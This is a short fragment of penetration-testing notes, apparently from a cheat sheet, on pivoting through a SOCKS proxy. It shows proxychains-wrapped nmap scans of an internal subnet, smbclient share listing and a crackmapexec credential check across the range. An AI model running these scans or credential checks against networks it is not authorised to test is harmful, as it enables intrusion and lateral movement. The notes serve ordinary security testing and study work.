proxychains -q nmap -sT -Pn -n -p 21,22,80,88,135,389,443,445,1433,3306,3389,5985,8080 --open 10.10.10.0/24 -oN internal.txt

# Verify the SOCKS proxy is actually up
ss -tlnp | grep 1080

# Use a portfwd'd port (NO proxychains — it's a real local port)
curl http://127.0.0.1:8080 ; nmap -sV -p 8080 127.0.0.1

# Route tools through the SOCKS proxy (after: echo 'socks5 127.0.0.1 1080' >> /etc/proxychains4.conf)
proxychains nmap -sT -Pn -p 22,80,443 10.10.10.5        # -sT + -Pn ALWAYS ; target by IP
proxychains curl http://10.10.10.5
proxychains smbclient -L //10.10.10.5/ -U 'user%pass'
proxychains crackmapexec smb 10.10.10.0/24 -u user -p pass

# DNS mangling symptom: chain line shows 224.0.0.1 or a wrong IP → use the internal IP,
# or uncomment 'proxy_dns' in /etc/proxychains4.conf
```